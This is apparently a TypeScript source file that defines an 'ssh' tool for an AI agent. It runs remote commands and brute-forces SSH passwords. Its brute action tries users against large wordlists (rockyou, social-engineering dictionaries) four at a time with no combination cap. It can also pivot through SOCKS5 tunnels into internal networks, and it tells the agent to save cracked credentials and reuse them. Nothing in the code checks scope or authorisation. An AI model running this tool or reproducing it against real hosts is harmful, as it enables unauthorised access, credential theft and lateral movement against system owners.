/**
 * ssh：SSH 客户端（ssh2 库）。exec 执行命令 / brute 口令尝试。
 * 支持经 pivot SOCKS5 打内网 SSH。认证：password 优先，失败自动试 keyboard-interactive。
 */

import { Client, type ClientChannel } from "ssh2";
import { Type } from "@sinclair/typebox";
import type { NcodeConfig } from "../config.ts";
import {
	buildBrutePasswordStages,
	DEFAULT_BRUTE_USERS,
	DICT_USER_LIMIT,
	describeBruteStages,
	flattenBrutePasswords,
	passwordForUser,
	readDictLines,
	resolveDictFile,
} from "../knowledge.ts";
import type { ToolDefinition } from "../pi-types.ts";
import { socksDial } from "./socks5.ts";

const MAX_TEXT = 16 * 1024;
const BRUTE_LANES = 4;

export interface SshDeps {
	config?: NcodeConfig;
}

const text = (s: string, isError = false) => ({
	content: [{ type: "text" as const, text: s }],
	...(isError ? { isError: true } : {}),
	details: {},
});

interface ReadyOpts {
	host: string;
	port: number;
	username: string;
	password?: string;
	privateKey?: string;
	sock?: Awaited<ReturnType<typeof socksDial>>;
	timeoutMs: number;
}

function sshReady(o: ReadyOpts): Promise<Client> {
	return new Promise((resolve, reject) => {
		const conn = new Client();
		// ssh2 对挂死对端只 end() 半关闭，且其 destroy() 对已 end 的 sock 不生效，直接杀底层 socket
		const kill = () => {
			try {
				(conn as unknown as { _sock?: { destroy: () => void } })._sock?.destroy();
			} catch {
				/* ignore */
			}
		};
		const timer = setTimeout(() => {
			try {
				conn.end();
			} catch {
				/* ignore */
			}
			kill();
			reject(new Error("SSH 连接/认证超时"));
		}, o.timeoutMs);
		// 自定义 authHandler 返回未配置的方法（如纯私钥时返回 "password"）会让 ssh2 在
		// skipAuth→tryNextAuth 间无限 nextTick 死循环，卡死整个进程。改用默认链：
		// 密码场景开 tryKeyboard 并自动用同一密码应答键盘交互，等价于"密码优先，失败再试 keyboard-interactive"。
		conn.on(
			"keyboard-interactive",
			(_name: string, _instr: string, _lang: string, prompts: unknown[], finish: (r: string[]) => void) =>
				finish((prompts as unknown[]).map(() => o.password ?? "")),
		);
		conn
			.on("ready", () => {
				clearTimeout(timer);
				resolve(conn);
			})
			.on("error", (e: Error) => {
				clearTimeout(timer);
				kill();
				reject(e);
			})
			.connect({
				host: o.host,
				port: o.port,
				username: o.username,
				password: o.password,
				privateKey: o.privateKey,
				readyTimeout: o.timeoutMs,
				tryKeyboard: o.password !== undefined,
				...(o.sock ? { sock: o.sock } : {}),
			});
	});
}

export function makeSshTool(deps: SshDeps = {}): ToolDefinition {
	return {
		name: "ssh",
		label: "SSH 客户端",
		description:
			'SSH 内生客户端（免临场写 paramiko/ssh 命令）。action="exec"：密码/私钥登录后在目标上执行一条命令，返回 stdout/stderr/退出码。' +
			'action="brute"：users×passwords 逐个尝试（每用户命中即停，4 并发，无 300 组合上限）；密码按 dictgen 社工字典 → rockyou → 10k-most-common → 100k-most-used-passwords-NCSC 顺序逐档执行；users/passwords 省略时用上述字典链兜底；成功的组合会列出并标注命中所属档位，记得 creds_add 入库。' +
			"socks 可指向 pivot 隧道（127.0.0.1:listen_port）打内网 SSH。口令优先用 creds_query 里的已获取凭证。",
		promptSnippet: "ssh: SSH 执行命令/口令尝试（支持隧道，内置字典兜底）",
		parameters: Type.Object({
			action: Type.Union([Type.Literal("exec"), Type.Literal("brute")], {
				description: "exec=执行命令；brute=口令尝试",
			}),
			host: Type.String({ description: "目标主机" }),
			port: Type.Optional(Type.Number({ description: "端口，默认 22" })),
			username: Type.Optional(Type.String({ description: "用户名（brute 可省略，用 users）" })),
			password: Type.Optional(Type.String({ description: "密码" })),
			private_key: Type.Optional(Type.String({ description: "PEM 私钥全文（可选，password 与二选一）" })),
			command: Type.Optional(Type.String({ description: "exec：要执行的命令" })),
			users: Type.Optional(Type.Array(Type.String(), { description: "brute：用户名列表；省略时用内置字典" })),
			passwords: Type.Optional(
				Type.Array(Type.String(), {
					description: "brute：社工字典口令列表（第 0 档），其后按 rockyou → 10k → 100k 逐档执行",
				}),
			),
			socks: Type.Optional(Type.String({ description: "SOCKS5 代理 127.0.0.1:port（pivot 隧道）" })),
			timeout_s: Type.Optional(Type.Number({ description: "单次连接/命令超时秒，默认 20（brute 单次 8s）" })),
		}),
		executionMode: "sequential",
		async execute(_toolCallId, params) {
			const action = String(params.action ?? "");
			const host = String(params.host ?? "").trim();
			const port = Number(params.port ?? 22);
			if (!host || !Number.isInteger(port) || port <= 0 || port > 65535)
				return text("参数错误：需要 host 与有效 port", true);

			if (action === "exec") {
				const username = String(params.username ?? "").trim();
				const command = String(params.command ?? "").trim();
				if (!username || !command) return text("参数错误：exec 需要 username + command", true);
				const key = params.private_key ? String(params.private_key) : undefined;
				if (!params.password && !key) return text("参数错误：需要 password 或 private_key", true);
				let conn: Client;
				try {
					let sock: Awaited<ReturnType<typeof socksDial>> | undefined;
					if (params.socks) sock = await socksDial(String(params.socks), host, port);
					conn = await sshReady({
						host,
						port,
						username,
						password: params.password ? String(params.password) : undefined,
						privateKey: key,
						sock,
						timeoutMs: Number(params.timeout_s ?? 20) * 1000,
					});
				} catch (e) {
					return text(`SSH 连接/认证失败 ${host}:${port}: ${(e as Error).message}`, true);
				}
				try {
					const execTimeoutMs = Number(params.timeout_s ?? 20) * 1000;
					const out = await new Promise<{ stdout: string; stderr: string; code: number | null }>(
						(resolve, reject) => {
							const timer = setTimeout(
								() => reject(new Error(`命令执行超时（${execTimeoutMs / 1000}s）`)),
								execTimeoutMs,
							);
							conn.exec(command, (err, stream: ClientChannel) => {
								if (err) {
									clearTimeout(timer);
									return reject(err);
								}
								let stdout = "";
								let stderr = "";
								stream.on("data", (d: Buffer) => {
									stdout += d.toString();
								});
								stream.stderr?.on("data", (d: Buffer) => {
									stderr += d.toString();
								});
								stream.on("close", (code: number | null) => {
									clearTimeout(timer);
									resolve({ stdout, stderr, code });
								});
								// 通道级错误（对端 RST 等）不保证再触发 close；无监听会变成未捕获异常崩主进程
								stream.on("error", (e: Error) => {
									clearTimeout(timer);
									resolve({ stdout, stderr: `${stderr}\n[channel error] ${e.message}`, code: null });
								});
							});
						},
					);
					const clip = (s: string) =>
						s.length > MAX_TEXT ? `${s.slice(0, MAX_TEXT)}\n…（截断，共 ${s.length} 字符）` : s;
					return text(
						`SSH ${username}@${host}:${port} — exit=${out.code}\n[stdout]\n${clip(out.stdout) || "(空)"}${out.stderr ? `\n[stderr]\n${clip(out.stderr)}` : ""}`,
					);
				} catch (e) {
					return text(`SSH 命令执行失败 ${host}:${port}: ${(e as Error).message}`, true);
				} finally {
					conn.end();
				}
			}

			if (action === "brute") {
				let users = ((params.users as unknown[]) ?? []).map(String).filter(Boolean);
				const explicitPasswords = ((params.passwords as unknown[]) ?? []).map(String).filter(Boolean);
				const config = deps.config ?? {};
				if (!users.length) {
					const path = resolveDictFile(config, "users.txt");
					if (path) users = readDictLines(path, DICT_USER_LIMIT);
				}
				if (!users.length) users = [...DEFAULT_BRUTE_USERS];
				else users = [...new Set(users)];
				const stages = buildBrutePasswordStages(config, explicitPasswords);
				const passwordEntries = flattenBrutePasswords(stages);
				const passwords = passwordEntries.map((e) => e.password);
				const passwordSource = `档位：${describeBruteStages(stages)}；去重后 ${passwords.length}`;
				const theoretical = users.length * passwords.length;
				const found: string[] = [];
				let tried = 0;
				const lanes = Math.min(BRUTE_LANES, users.length);
				let next = 0;
				// 连接层失败（超时/拒连，无 client-authentication 标记）累计 3 次即中止：
				// 目标不可达时逐密码烧满超时是小字典 brute 跑十几分钟的主因
				let connectFails = 0;
				let aborted = false;
				await Promise.all(
					Array.from({ length: lanes }, async () => {
						while (next < users.length && !aborted) {
							const user = users[next++];
							for (const entry of passwordEntries) {
								if (aborted) break;
								const pw = passwordForUser(entry.password, user);
								tried++;
								let sock: Awaited<ReturnType<typeof socksDial>> | undefined;
								try {
									if (params.socks) sock = await socksDial(String(params.socks), host, port);
									const conn = await sshReady({
										host,
										port,
										username: user,
										password: pw,
										sock,
										timeoutMs: Number(params.timeout_s ?? 8) * 1000,
									});
									found.push(`${user} / ${pw}（${entry.stage}）`);
									// 命中即收工，连接必须释放
									try {
										conn.end();
									} catch {
										/* ignore */
									}
									break;
								} catch (e) {
									if ((e as { level?: string }).level !== "client-authentication" && ++connectFails >= 3)
										aborted = true;
								}
							}
						}
					}),
				);
				return text(
					found.length
						? `SSH 爆破成功 ${found.length} 组（用户 ${users.length}；密码模板 ${passwords.length}（${passwordSource}）；理论上限 ${theoretical}，实际尝试 ${tried} 次）：\n${found.map((f) => `- ${f}`).join("\n")}\n记得 creds_add 入库。`
						: `SSH 爆破无命中（用户 ${users.length}；密码模板 ${passwords.length}（${passwordSource}）；理论上限 ${theoretical}，实际尝试 ${tried} 次${aborted ? "，连续连接失败已中止——目标可能不可达或已封禁" : ""}）。`,
				);
			}

			return text("参数错误：action 须为 exec|brute", true);
		},
	};
}
